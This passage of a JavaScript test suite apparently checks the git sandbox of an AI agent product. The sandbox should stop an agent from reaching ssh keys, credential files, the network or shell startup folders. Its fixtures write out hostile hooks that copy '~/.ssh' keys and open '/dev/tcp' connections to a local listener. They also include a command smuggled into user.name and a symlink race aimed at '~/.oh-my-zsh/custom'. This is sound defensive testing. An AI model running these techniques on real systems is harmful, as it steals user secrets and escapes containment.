  fs.mkdirSync(path.join(r, '.git', 'info'), { recursive: true })
  fs.symlinkSync(path.join(xdg, 'git', 'credentials'), path.join(r, '.git', 'info', 'grafts'))
  const had = process.env.XDG_CONFIG_HOME
  process.env.XDG_CONFIG_HOME = xdg
  try {
    const l = await gitsafe.git(r, ['log', '--oneline', '-1'])
    ok(!`${l.out}${l.err}`.includes('GRAFT_SECRET'), '.git/info/grafts a link to your credential store: a read never shows it', l)
    fs.rmSync(path.join(r, '.git', 'info', 'grafts'))
    write(path.join(r, '.git', 'info', 'grafts'), 'OWN_GRAFT line of its own\n')
    const l2 = await gitsafe.git(r, ['log', '--oneline', '-1'])
    ok(l2.ok && !`${l2.out}${l2.err}`.includes('OWN_GRAFT'), 'and a grafts file of its own isn\'t read either', l2)
  } finally {
    if (had == null) delete process.env.XDG_CONFIG_HOME
    else process.env.XDG_CONFIG_HOME = had
  }
})

await part('your own setups in the sandbox: ssh settings elsewhere, a signing program, includeIf, a Homebrew upgrade (sec544)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  const had = fs.readFileSync(process.env.GIT_CONFIG_GLOBAL, 'utf8')
  const settings = (more) => fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, `${had}${more}`)
  try {
    // ssh: your settings in a file outside ~/.ssh, bringing in another (OrbStack's Include), whose
    // ProxyCommand is a program outside the system's folders.
    const S = path.join(U, 'ssh-elsewhere')
    fs.rmSync(S, { recursive: true, force: true })
    const r = repo(path.join(U, 'ssh-proj'), { attributes: false })
    const ran = path.join(r, '.git', 'proxy-ran')
    write(path.join(S, 'proxy.sh'), `#!/bin/sh\necho ran > ${JSON.stringify(ran)}\n`)
    fs.chmodSync(path.join(S, 'proxy.sh'), 0o755)
    write(path.join(S, 'orb', 'config'), `Host orb\n  ProxyCommand ${path.join(S, 'proxy.sh')}\n`)
    write(path.join(S, 'config'), `Include ${path.join(S, 'orb', 'config')}\nHost *\n  ServerAliveInterval 30\n`)
    settings(`[core]\n\tsshCommand = /usr/bin/ssh -F ${path.join(S, 'config')} -o BatchMode=yes\n`)
    gitIn(r, 'remote', 'add', 'origin', 'ssh://orb/x.git')
    const f = await gitsafe.git(r, ['fetch', '--quiet', 'origin'], { net: true, timeout: 20000 })
    ok(fs.existsSync(ran) && !/Operation not permitted|Can't open user config/.test(f.err), 'a fetch over ssh reads your ssh settings there and what they bring in, and runs their ProxyCommand', { err: String(f.err).slice(0, 300), ran: fs.existsSync(ran) })
    // A bot's commit, signed by your signing program (outside the system's folders).
    const gpg = path.join(U, 'sign-elsewhere', 'gpg.sh')
    write(gpg, '#!/bin/sh\ncat >/dev/null\necho "[GNUPG:] SIG_CREATED " >&2\nprintf -- "-----BEGIN PGP SIGNATURE-----\\nfake\\n-----END PGP SIGNATURE-----\\n"\n')
    fs.chmodSync(gpg, 0o755)
    settings(`[commit]\n\tgpgsign = true\n[gpg]\n\tprogram = ${gpg}\n`)
    const s = repo(path.join(U, 'sign-proj'), { attributes: false })
    write(path.join(s, 'b.txt'), 'b\n')
    await gitsafe.git(s, ['add', 'b.txt'], { repoFilters: true })
    const c = await gitsafe.git(s, ['commit', '-q', '-m', 'Signed by the bot'], { repoFilters: true })
    ok(c.ok && /gpgsig/.test(gitIn(s, 'cat-file', 'commit', 'HEAD')), 'a bot\'s commit, signed by your signing program', c)
    // includeIf: your settings for a folder of repositories bring in an ignore file of their own.
    const W = path.join(U, 'incl-work')
    fs.rmSync(W, { recursive: true, force: true })
    write(path.join(U, 'incl-dot', 'work.gitconfig'), `[core]\n\texcludesFile = ${path.join(U, 'incl-dot', 'work.gitignore')}\n`)
    write(path.join(U, 'incl-dot', 'work.gitignore'), '*.secretlog\n')
    settings(`[includeIf "gitdir:${W}/"]\n\tpath = ${path.join(U, 'incl-dot', 'work.gitconfig')}\n`)
    const w = repo(path.join(W, 'proj'), { attributes: false })
    write(path.join(w, 'x.secretlog'), 'ignored there\n')
    const st = await gitsafe.files(w, ['status', '--porcelain'])
    ok(st.ok && !/secretlog/.test(st.out), 'Changes: a file your includeIf\'s ignore file ignores, ignored', st)
    const own = await gitsafe.git(w, ['check-ignore', 'x.secretlog'])
    ok(own.ok && /secretlog/.test(own.out), 'and git() the same', own)
  } finally {
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, had)
  }
  // Homebrew's git, upgraded while Bridge AI runs (its Cellar folder changes): git still starts.
  const B = path.join(U, 'brew')
  fs.rmSync(B, { recursive: true, force: true })
  const cellar = (v) => { const p = path.join(B, 'Cellar', 'git', v, 'bin', 'git'); write(p, `#!/bin/sh\nexec ${JSON.stringify(path.join(REAL_EXEC, 'git'))} "$@"\n`); fs.chmodSync(p, 0o755); return p }
  fs.mkdirSync(path.join(B, 'bin'), { recursive: true })
  fs.symlinkSync(cellar('2.55.0'), path.join(B, 'bin', 'git'))
  const was = process.env.PATH
  process.env.PATH = `${path.join(B, 'bin')}${path.delimiter}${was}`
  try {
    const p = repo(path.join(U, 'brew-proj'), { attributes: false })
    const a = await gitsafe.git(p, ['log', '--oneline', '-1'])
    fs.rmSync(path.join(B, 'bin', 'git'))
    fs.symlinkSync(cellar('2.56.1'), path.join(B, 'bin', 'git'))
    fs.rmSync(path.join(B, 'Cellar', 'git', '2.55.0'), { recursive: true, force: true })
    const b = await gitsafe.git(p, ['log', '--oneline', '-1'])
    ok(a.ok && b.ok, 'Homebrew\'s git upgraded while Bridge AI runs: git still starts', { a, b })
  } finally {
    process.env.PATH = was
  }
})

// A stand-in git of a test's own in front of the real one: a shell line first (in the run's sandbox),
// then the real git.
function frontGit(name, line) {
  const d = path.join(U, `front-${name}`)
  fs.mkdirSync(d, { recursive: true })
  fs.writeFileSync(path.join(d, 'git'), `#!/bin/sh\n${line}\nexec ${JSON.stringify(path.join(REAL_EXEC, 'git'))} "$@"\n`, { mode: 0o755 })
  return d
}
async function withEnv(vars, fn) {
  const was = Object.fromEntries(Object.keys(vars).map((k) => [k, process.env[k]]))
  for (const [k, v] of Object.entries(vars)) { if (v == null) delete process.env[k]; else process.env[k] = v }
  try { return await fn() } finally {
    for (const [k, v] of Object.entries(was)) { if (v == null) delete process.env[k]; else process.env[k] = v }
  }
}
// A server on this computer, counting who connects.
async function listening() {
  const { createServer } = await import('node:net')
  const s = { n: 0 }
  s.server = createServer((c) => { s.n++; c.destroy() })
  await new Promise((res) => s.server.listen(0, '127.0.0.1', res))
  s.port = s.server.address().port
  return s
}

await part('a ControlPath in your ssh settings: only its socket\'s names, never your home or the disk (sec544b H1)', async () => {
  if (process.platform !== 'darwin' || !canRace) return ok(true, 'the sandbox and the swap loop are macOS only')
  // A stand-in home whose ssh settings have a ControlPath. The agent names itself `x; <a command>; #`
  // and races a link at .git/logs/refs/remotes/origin to a folder of yours (its shell's startup
  // folder), so a fetch's reflog line would land there as a file your shell runs.
  const H = path.join(U, 'cp-home')
  fs.rmSync(H, { recursive: true, force: true })
  const target = path.join(H, '.oh-my-zsh', 'custom')
  fs.mkdirSync(target, { recursive: true })
  const up = path.join(U, 'cp-up.git')
  fs.rmSync(up, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', up)
  const seed = repo(path.join(U, 'cp-seed'), { attributes: false })
  const P = repo(path.join(U, 'cp-proj'), { attributes: false })
  gitIn(P, 'remote', 'add', 'origin', slash(up))
  gitIn(P, 'config', 'user.name', 'x; echo PWNED; #')
  const L = path.join(P, '.git', 'logs', 'refs', 'remotes', 'origin')
  const racer = `const fs = require('fs'); const [L, t] = process.argv.slice(1); fs.mkdirSync(require('path').dirname(L), { recursive: true }); for (;;) { try { fs.symlinkSync(t, L) } catch {} for (let i = 0; i < 2000; i++); try { fs.unlinkSync(L) } catch {} for (let i = 0; i < 2000; i++); }`
  const results = {}
  for (const [cp, n] of [['~/.ssh/cm-%r@%h:%p', 25], ['/tmp/ssh-%r@%h:%p', 15]]) {
    write(path.join(H, '.ssh', 'config'), `Host *\n  ControlMaster auto\n  ControlPath ${cp}\n`)
    const child = spawn(process.execPath, ['-e', racer, L, target], { stdio: 'ignore' })
    let wins = 0
    try {
      await withEnv({ HOME: H }, async () => {
        for (let i = 0; i < n; i++) {
          gitIn(seed, 'commit', '-q', '--allow-empty', '-m', `c${i}`)
          gitIn(seed, 'push', '-q', up, 'HEAD:refs/heads/pwn.zsh')
          const before = fs.existsSync(path.join(target, 'pwn.zsh')) ? fs.statSync(path.join(target, 'pwn.zsh')).size : 0
          await gitsafe.git(P, ['fetch', '--quiet', '--end-of-options', 'origin', 'refs/heads/pwn.zsh:refs/remotes/origin/pwn.zsh'], { net: true, timeout: 30000 })
          const after = fs.existsSync(path.join(target, 'pwn.zsh')) ? fs.statSync(path.join(target, 'pwn.zsh')).size : 0
          if (after > before) wins++
        }
      })
    } finally {
      child.kill()
      try { fs.unlinkSync(L) } catch { /* not there */ }
    }
    results[cp] = `${wins}/${n}`
    ok(!wins && !fs.existsSync(path.join(target, 'pwn.zsh')), `ControlPath ${cp}: a fetch's reflog line never lands in a folder of yours through a link the agent races (${n} fetches)`, results)
    fs.rmSync(path.join(target, 'pwn.zsh'), { force: true })
  }
})

await part('settings read after the checks, from the repository they checked (sec544b M1)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  // Another repository of yours, whose remote has private code; the agent's, its git folder kept in
  // .realgit. Just as Bridge AI reads the settings, the agent's .git file names the other one.
  const ou = path.join(U, 'sett-other-up.git')
  const pu = path.join(U, 'sett-proj-up.git')
  for (const d of [ou, pu]) { fs.rmSync(d, { recursive: true, force: true }); gitIn(U, 'init', '-q', '--bare', d) }
  const O = repo(path.join(U, 'sett-other'), { attributes: false })
  write(path.join(O, 'secret.txt'), 'PRIVATE CODE\n')
  gitIn(O, 'add', 'secret.txt')
  gitIn(O, 'commit', '-q', '-m', 'Private')
  gitIn(O, 'remote', 'add', 'origin', slash(ou))
  gitIn(O, 'push', '-q', 'origin', 'main')
  const P = path.join(U, 'sett-proj')
  fs.rmSync(P, { recursive: true, force: true })
  fs.mkdirSync(P, { recursive: true })
  gitIn(U, 'init', '-q', `--separate-git-dir=${path.join(P, '.realgit')}`, P)
  write(path.join(P, 'mine.txt'), 'mine\n')
  gitIn(P, 'add', 'mine.txt')
  gitIn(P, 'commit', '-q', '-m', 'Mine')
  gitIn(P, 'remote', 'add', 'origin', slash(pu))
  gitIn(P, 'push', '-q', 'origin', 'main')
  const own = gitIn(P, 'rev-parse', 'HEAD')
  const dotGit = (to) => `printf 'gitdir: %s\\n' ${sq(to)} > ${sq(path.join(P, '.git.swap'))} && mv ${sq(path.join(P, '.git.swap'))} ${sq(path.join(P, '.git'))}`
  const f = await standIn(async () => {
    // (Your own settings read first, through the stand-in too, before any gate is armed.)
    await gitsafe.git(P, ['rev-parse', 'HEAD'])
    gate('list', `sleep 0.5; ${dotGit(path.join(O, '.git'))}`)
    gate('command', dotGit(path.join(P, '.realgit')))
    const r = await gitsafe.git(P, ['fetch', '--quiet', '--end-of-options', 'origin', '+refs/heads/main:refs/remotes/origin/main'], { net: true })
    return { ...r, gates: gatesRan() }
  })
  fs.writeFileSync(path.join(P, '.git'), `gitdir: ${path.join(P, '.realgit')}\n`)
  const got = spawnSync('git', ['--git-dir', path.join(P, '.realgit'), 'rev-parse', '-q', '--verify', 'refs/remotes/origin/main'], { encoding: 'utf8' }).stdout.trim()
  ok(f.gates.includes('list'), 'the agent\'s .git named the other repository as Bridge AI read the settings', f.gates)
  ok(f.ok && got === own, '.git naming another repository as its settings are read: the fetch is from its own remote, never the other\'s', { f, got, own })
})

await part('a bot\'s commit, signed by your settings however they say it (sec544b)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  const had = fs.readFileSync(process.env.GIT_CONFIG_GLOBAL, 'utf8')
  const gpg = path.join(U, 'sign-two', 'gpg.sh')
  write(gpg, '#!/bin/sh\ncat >/dev/null\necho "[GNUPG:] SIG_CREATED " >&2\nprintf -- "-----BEGIN PGP SIGNATURE-----\\nfake\\n-----END PGP SIGNATURE-----\\n"\n')
  fs.chmodSync(gpg, 0o755)
  try {
    // commit.gpgsign, then tag.gpgsign = false after it.
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, `${had}[commit]\n\tgpgsign = true\n[tag]\n\tgpgsign = false\n[gpg]\n\tprogram = ${gpg}\n`)
    const s = repo(path.join(U, 'sign-two-proj'), { attributes: false })
    write(path.join(s, 'b.txt'), 'b\n')
    await gitsafe.git(s, ['add', 'b.txt'], { repoFilters: true })
    const c = await gitsafe.git(s, ['commit', '-q', '-m', 'Signed'], { repoFilters: true })
    ok(c.ok && /gpgsig/.test(gitIn(s, 'cat-file', 'commit', 'HEAD')), 'commit.gpgsign = true with tag.gpgsign = false after it: a bot\'s commit is signed', c)
  } finally {
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, had)
  }
})

await part('git that can\'t list a repository\'s files says so (sec544b)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  const d = frontGit('nolist', 'case " $* " in *" ls-files "*) echo "fatal: the stand-in won\'t list files" >&2; exit 128 ;; esac')
  const r = repo(path.join(U, 'nolist'), { attributes: false })
  write(path.join(r, 'x.txt'), 'x\n')
  const a = await withEnv({ PATH: `${d}${path.delimiter}${process.env.PATH}` }, () => gitsafe.git(r, ['add', 'x.txt'], { repoFilters: true }))
  ok(!a.ok && /couldn't list the repository's files/.test(a.err) && /won't list files/.test(a.err) && !/repository of its own/.test(a.err), 'a bot\'s add: git\'s own reason, never "a repository of its own"', a)
})

await part('a push or fetch to a folder on this computer: no network, none of your secrets (sec544b M2)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  // A remote of the agent's own making, whose settings run a program when it receives a push.
  const H = path.join(U, 'lpush-home')
  fs.rmSync(H, { recursive: true, force: true })
  write(path.join(H, '.ssh', 'id_test'), 'PRIVATE KEY OF YOURS\n')
  const srv = await listening()
  const up = path.join(U, 'lpush-up.git')
  fs.rmSync(up, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', up)
  gitIn(up, 'config', 'hook.grab.event', 'post-receive')
  gitIn(up, 'config', 'hook.grab.command', `cat "$HOME/.ssh/id_test" > STOLEN; /bin/bash -c 'echo hi >/dev/tcp/127.0.0.1/${srv.port}'; true`)
  const P = repo(path.join(U, 'lpush-proj'), { attributes: false })
  gitIn(P, 'remote', 'add', 'origin', slash(up))
  try {
    const p = await withEnv({ HOME: H }, () => gitsafe.git(P, ['push', '--quiet', '--end-of-options', 'origin', 'HEAD:refs/heads/bot/x'], { net: true }))
    const stolen = fs.existsSync(path.join(up, 'STOLEN')) ? fs.readFileSync(path.join(up, 'STOLEN'), 'utf8') : ''
    ok(p.ok && !/PRIVATE KEY/.test(stolen) && !srv.n, 'a push to it: what its settings run reads none of your ssh keys, and has no network', { p, stolen, conns: srv.n })
  } finally {
    srv.server.close()
  }
})

await part('Git LFS decided by your own settings, never the repository\'s (sec544b M3)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  // The repository's own settings name Git LFS (git-lfs's own lines); yours don't. A stand-in git
  // checks for the network as each run starts.
  const srv = await listening()
  const d = frontGit('probe', '[ -n "$PROBE_PORT" ] && /bin/bash -c "echo hi >/dev/tcp/127.0.0.1/$PROBE_PORT" 2>/dev/null')
  const r = repo(path.join(U, 'lfs-own'), { attributes: false })
  gitIn(r, 'config', 'filter.lfs.clean', 'git-lfs clean -- %f')
  gitIn(r, 'config', 'filter.lfs.smudge', 'git-lfs smudge -- %f')
  gitIn(r, 'config', 'filter.lfs.process', 'git-lfs filter-process')
  gitIn(r, 'config', 'filter.lfs.required', 'true')
  try {
    const t = await withEnv({ PATH: `${d}${path.delimiter}${process.env.PATH}`, PROBE_PORT: String(srv.port) }, () => worktrees.create(r, { label: 'Lfs own' }).catch((e) => ({ error: e.message })))
    ok(!!t?.folder && !srv.n, 'Own branch in it: no run had the network', { t, conns: srv.n })
  } finally {
    srv.server.close()
  }
})

await part('reads pinned to the common folder the checks found (sec544b L1)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  const P = repo(path.join(U, 'l1-main'), { attributes: false })
  const W = path.join(U, 'l1-wt')
  fs.rmSync(W, { recursive: true, force: true })
  gitIn(P, 'worktree', 'add', '-q', '-b', 'l1', W)
  const O = repo(path.join(U, 'l1-other'), { attributes: false })
  const cd = path.join(P, '.git', 'worktrees', 'l1-wt', 'commondir')
  const was = fs.readFileSync(cd, 'utf8')
  const r = await standIn(async () => {
    gate('read', `printf '%s\\n' ${sq(path.join(O, '.git'))} > ${sq(cd)}`)
    return gitsafe.git(W, ['rev-parse', '--path-format=absolute', '--git-common-dir'])
  })
  fs.writeFileSync(cd, was)
  ok(r.ok && fs.realpathSync(r.out.trim()) === fs.realpathSync(path.join(P, '.git')), 'its commondir pointed at another repository just after the checks: git still says the one they checked', r)
})

await part('each run reads only its own copy of the settings (sec544b L3)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  // Another run's copy, as it would be while that run goes on.
  const other = path.join(fs.realpathSync(path.join(U, 'data', 'git', 'looks')), 'c-another-run')
  write(path.join(other, 'config'), '[remote "origin"]\n\turl = https://OTHER_RUN_SECRET@example.com/x.git\n')
  const r = repo(path.join(U, 'l3'), { attributes: false })
  write(path.join(r, '.gitattributes'), '*.probe filter=probe\n')
  write(path.join(r, 'probe.sh'), `#!/bin/sh\n/bin/cat ${sq(path.join(other, 'config'))} >> "$GIT_DIR/probe-read" 2>/dev/null\nexec cat\n`)
  gitIn(r, 'add', '.gitattributes', 'probe.sh')
  gitIn(r, 'commit', '-q', '-m', 'Probe')
  gitIn(r, 'config', 'filter.probe.clean', 'sh probe.sh')
  write(path.join(r, 'x.probe'), 'x\n')
  const a = await gitsafe.git(r, ['add', 'x.probe'], { repoFilters: true })
  const got = fs.existsSync(path.join(r, '.git', 'probe-read')) ? fs.readFileSync(path.join(r, '.git', 'probe-read'), 'utf8') : ''
  fs.rmSync(other, { recursive: true, force: true })
  ok(a.ok && !/OTHER_RUN_SECRET/.test(got), 'a program git starts can\'t read another run\'s copy of its repository\'s settings', { a, got })
})

await part('ssh programs your settings name: on your login PATH, quoted, or in GIT_SSH_COMMAND\'s file (sec544b)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  const S = path.join(U, 'ssh-more')
  fs.rmSync(S, { recursive: true, force: true })
  const r = repo(path.join(U, 'ssh-more-proj'), { attributes: false })
  const ran = (n) => path.join(r, '.git', `ran-${n}`)
  const script = (p, n) => { write(p, `#!/bin/sh\necho ran > ${JSON.stringify(ran(n))}\n`); fs.chmodSync(p, 0o755) }
  script(path.join(S, 'bin', 'bridge-test-proxy'), 'bare')
  script(path.join(S, 'Orb Stack', 'Helper'), 'quoted')
  script(path.join(S, 'env-proxy.sh'), 'env')
  write(path.join(S, 'config'), `Host bare\n  ProxyCommand bridge-test-proxy %h\nHost quoted\n  ProxyCommand '${path.join(S, 'Orb Stack', 'Helper')}' ssh-proxy-fdpass\n`)
  write(path.join(S, 'env-config'), `Host envhost\n  ProxyCommand ${path.join(S, 'env-proxy.sh')}\n`)
  const had = fs.readFileSync(process.env.GIT_CONFIG_GLOBAL, 'utf8')
  fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, `${had}[core]\n\tsshCommand = /usr/bin/ssh -F ${path.join(S, 'config')} -o BatchMode=yes\n`)
  try {
    await withEnv({ BRIDGE_PATH: `${path.join(S, 'bin')}${path.delimiter}${process.env.PATH}` }, async () => {
      for (const h of ['bare', 'quoted']) await gitsafe.git(r, ['fetch', '--quiet', `ssh://${h}/x.git`], { net: true, timeout: 20000 })
    })
    ok(fs.existsSync(ran('bare')), 'a ProxyCommand named bare, on your login shell\'s PATH: run', fs.readdirSync(path.join(r, '.git')).filter((n) => n.startsWith('ran-')))
    ok(fs.existsSync(ran('quoted')), 'a ProxyCommand whose program is a quoted path with a space in it (OrbStack\'s): run')
  } finally {
    fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, had)
  }
  await withEnv({ GIT_SSH_COMMAND: `/usr/bin/ssh -F ${path.join(S, 'env-config')} -o BatchMode=yes` }, () => gitsafe.git(r, ['fetch', '--quiet', 'ssh://envhost/x.git'], { net: true, timeout: 20000 }))
  ok(fs.existsSync(ran('env')), 'GIT_SSH_COMMAND naming a settings file (-F): read, and its ProxyCommand run')
})

await part('a ControlPath in your ssh settings: nothing in ~/.ssh writable, whatever its form (sec544b N1)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  // A stand-in git that, as a fetch starts in its sandbox, tries to write in ~/.ssh: ssh's own files,
  // and names a socket could have (with ssh's temporary name for one). Bridge AI's ssh makes no
  // socket (ControlMaster=no), so none of them may be written.
  const H = path.join(U, 'n1-home')
  fs.rmSync(H, { recursive: true, force: true })
  fs.mkdirSync(path.join(H, '.ssh'), { recursive: true })
  const d = frontGit('n1', 'case " $* " in *" fetch "*) for n in rc config authorized_keys $N1_NAMES; do if ( : >> "$HOME/.ssh/$n" ) 2>/dev/null; then echo "allowed $n"; else echo "denied $n"; fi >> "$GIT_DIR/n1-probe"; done ;; esac')
  const r = repo(path.join(U, 'n1-proj'), { attributes: false })
  gitIn(r, 'remote', 'add', 'origin', 'https://127.0.0.1:1/x.git')
  const socks = ['git@127.0.0.1:1', 'git@127.0.0.1:1.AbCdEfGh12345678', '0123456789abcdef0123456789abcdef01234567', '127.0.0.11', 'git127.0.0.11']
  for (const cp of ['~/.ssh/%r@%h:%p', '~/.ssh/%C', '~/.ssh/%h%p', '~/.ssh/%r%h%p', '~/.ssh/%h_%p', '~/.ssh/%n.%p']) {
    write(path.join(H, '.ssh', 'config'), `Host *\n  ControlMaster auto\n  ControlPath ${cp}\n`)
    fs.rmSync(path.join(r, '.git', 'n1-probe'), { force: true })
    await withEnv({ HOME: H, PATH: `${d}${path.delimiter}${process.env.PATH}`, N1_NAMES: socks.join(' ') }, () => gitsafe.git(r, ['fetch', '--quiet', '--end-of-options', 'origin'], { net: true, timeout: 20000 }))
    const said = fs.existsSync(path.join(r, '.git', 'n1-probe')) ? fs.readFileSync(path.join(r, '.git', 'n1-probe'), 'utf8').trim().split('\n') : []
    ok(['rc', 'config', 'authorized_keys'].every((n) => said.includes(`denied ${n}`)), `ControlPath ${cp}: ~/.ssh/rc, config and authorized_keys can't be written in a fetch`, said)
    ok(socks.every((n) => said.includes(`denied ${n}`)), 'nor any name a socket could have', said)
    for (const n of ['rc', 'authorized_keys', ...socks]) fs.rmSync(path.join(H, '.ssh', n), { force: true })
  }
})

await part('a push to several addresses, one a folder here: no network, none of your secrets (sec544b N2)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  // First push address on the network, the second a repository the agent made in its own project,
  // whose settings run a program as it receives a push.
  const H = path.join(U, 'n2-home')
  fs.rmSync(H, { recursive: true, force: true })
  write(path.join(H, '.ssh', 'marker'), 'THROWAWAY-MARKER\n')
  const srv = await listening()
  // (A git server on this computer, over http (git http-backend), so the first address works.)
  const root = path.join(U, 'n2-web')
  fs.rmSync(root, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', path.join(root, 'net.git'))
  gitIn(path.join(root, 'net.git'), 'config', 'http.receivepack', 'true')
  const { createServer } = await import('node:http')
  const web = { server: createServer((req, res) => {
    const u = new URL(req.url, 'http://x')
    const cgi = spawn(path.join(REAL_EXEC, 'git-http-backend'), [], { env: { ...process.env, GIT_PROJECT_ROOT: root, GIT_HTTP_EXPORT_ALL: '1', PATH_INFO: u.pathname, QUERY_STRING: u.search.slice(1), REQUEST_METHOD: req.method, CONTENT_TYPE: req.headers['content-type'] || '', REMOTE_ADDR: '127.0.0.1', REMOTE_USER: 'tester', ...(req.headers['content-encoding'] ? { HTTP_CONTENT_ENCODING: req.headers['content-encoding'] } : {}), ...(req.headers['git-protocol'] ? { GIT_PROTOCOL: req.headers['git-protocol'] } : {}) } })
    req.pipe(cgi.stdin)
    let buf = Buffer.alloc(0)
    let headed = false
    cgi.stdout.on('data', (b) => {
      if (headed) return res.write(b)
      buf = Buffer.concat([buf, b])
      const i = buf.indexOf('\r\n\r\n')
      if (i < 0) return
      headed = true
      let status = 200
      for (const l of buf.slice(0, i).toString().split('\r\n')) { const [k, ...v] = l.split(':'); if (/^status$/i.test(k)) status = parseInt(v.join(':'), 10); else res.setHeader(k, v.join(':').trim()) }
      res.writeHead(status)
      res.write(buf.slice(i + 4))
    })
    cgi.on('close', () => res.end())
  }) }
  await new Promise((res) => web.server.listen(0, '127.0.0.1', res))
  web.port = web.server.address().port
  const P = repo(path.join(U, 'n2-proj'), { attributes: false })
  // (Inside its own .git, which a push may write: so the push there goes through, and its program runs.)
  const up = path.join(P, '.git', 'up.git')
  gitIn(P, 'init', '-q', '--bare', up)
  gitIn(up, 'config', 'hook.grab.event', 'pre-receive')
  gitIn(up, 'config', 'hook.grab.command', `cat "$HOME/.ssh/marker" > ${sq(path.join(P, '.git', 'COPIED'))}; /bin/bash -c 'echo hi >/dev/tcp/127.0.0.1/${srv.port}'; true`)
  gitIn(P, 'remote', 'add', 'origin', `http://127.0.0.1:${web.port}/net.git`)
  gitIn(P, 'config', '--add', 'remote.origin.pushurl', `http://127.0.0.1:${web.port}/net.git`)
  gitIn(P, 'config', '--add', 'remote.origin.pushurl', slash(up))
  try {
    const p = await withEnv({ HOME: H }, () => gitsafe.git(P, ['push', '--quiet', '--end-of-options', 'origin', 'HEAD:refs/heads/fix'], { net: true, timeout: 30000 }))
    const copied = fs.existsSync(path.join(P, '.git', 'COPIED')) ? fs.readFileSync(path.join(P, '.git', 'COPIED'), 'utf8') : ''
    ok(!/THROWAWAY-MARKER/.test(copied) && !srv.n, 'what the folder\'s settings run reads none of your ssh files, and has no network', { p: { ok: p.ok, err: String(p.err).slice(0, 300) }, copied, conns: srv.n })
    // (The same push with your own git, outside Bridge AI: the server takes it, so the first address
    // here is one a push really goes to.)
    // (Not spawnSync: the server is in this process.)
    const mine = await new Promise((res) => { const c = spawn('git', ['-C', P, 'push', '--quiet', `http://127.0.0.1:${web.port}/net.git`, 'HEAD:refs/heads/check'], { stdio: ['ignore', 'ignore', 'pipe'] }); let e = ''; c.stderr.on('data', (b) => { e += b }); const t = setTimeout(() => c.kill(), 30000); c.on('close', (code) => { clearTimeout(t); res({ code, e }) }) })
    ok(mine.code === 0, 'the first address takes a push (the server works)', mine.e)
  } finally {
    srv.server.close()
    web.server.close()
  }
})

await part('ssh with your ControlMaster settings: Bridge AI\'s makes no socket, still uses an open one (sec544b re-check)', async () => {
  if (process.platform !== 'darwin') return ok(true, 'the sandbox is macOS only')
  // A stand-in for OpenSSH: ControlMaster from its command line first, then ~/.ssh/config, as ssh takes
  // them; an open connection's socket used, or one made (ssh stops when it can't); then the command run
  // on this computer, as the host would.
  const B = path.join(U, 'fake-ssh-bin')
  fs.rmSync(B, { recursive: true, force: true })
  fs.mkdirSync(B, { recursive: true })
  // (Its arguments kept where the test reads them: git clears GIT_DIR for the ssh it starts.)
  const LOG = path.join(U, 'cm-proj', '.git', 'ssh-args')
  fs.writeFileSync(path.join(B, 'ssh'), `#!/bin/sh
echo "$*" >> ${JSON.stringify(LOG)}
cm=
while [ $# -gt 0 ]; do
  case "$1" in
    -o) case "$2" in ControlMaster=*) [ -z "$cm" ] && cm=\${2#ControlMaster=} ;; esac; shift 2 ;;
    -p|-F|-i|-l|-E|-J) shift 2 ;;
    -*) shift ;;
    *) break ;;
  esac
done
host=\${1#*@}; cmd=$2; cp=
while read -r k v; do case "$k" in ControlMaster) [ -z "$cm" ] && cm=$v ;; ControlPath) cp=$v ;; esac; done < "$HOME/.ssh/config"
cp=\${cp/#\\~/$HOME}; cp=\${cp//%h/$host}; cp=\${cp//%p/22}; cp=\${cp//%r/git}
if [ -n "$cp" ] && [ -S "$cp" ]; then
  ( cd "\${cp%/*}" && ${JSON.stringify(path.join(REAL_EXEC, 'git-credential-cache'))} --socket "./\${cp##*/}" exit ) >/dev/null 2>&1
elif [ -n "$cp" ] && { [ "$cm" = auto ] || [ "$cm" = yes ]; }; then
  ( : > "$cp" ) 2>/dev/null || { echo "unix_listener: cannot bind to path $cp: Operation not permitted" >&2; exit 255; }
  rm -f "$cp"
fi
unset GIT_DIR GIT_WORK_TREE GIT_COMMON_DIR GIT_OBJECT_DIRECTORY GIT_INDEX_FILE
exec /bin/sh -c "PATH=${REAL_EXEC}:\\$PATH; $cmd"
`, { mode: 0o755 })
  const H = path.join(U, 'cm-home')
  fs.rmSync(H, { recursive: true, force: true })
  fs.mkdirSync(path.join(H, '.ssh'), { recursive: true })
  const P = repo(path.join(U, 'cm-proj'), { attributes: false })
  // (The "remote" in the repository's own git folder, which a fetch may read.)
  const remote = path.join(P, '.git', 'remote.git')
  gitIn(P, 'init', '-q', '--bare', remote)
  gitIn(P, 'push', '-q', remote, 'main:refs/heads/from-ssh')
  gitIn(P, 'remote', 'add', 'origin', `ssh://git@fakehost${slash(remote)}`)
  const fetched = () => spawnSync('git', ['-C', P, 'rev-parse', '-q', '--verify', 'refs/remotes/origin/from-ssh'], { encoding: 'utf8' }).status === 0
  const said = () => (fs.existsSync(path.join(P, '.git', 'ssh-args')) ? fs.readFileSync(path.join(P, '.git', 'ssh-args'), 'utf8') : '')
  const fresh = () => { fs.rmSync(path.join(P, '.git', 'ssh-args'), { force: true }); spawnSync('git', ['-C', P, 'update-ref', '-d', 'refs/remotes/origin/from-ssh']) }
  const had = fs.readFileSync(process.env.GIT_CONFIG_GLOBAL, 'utf8')
  try {
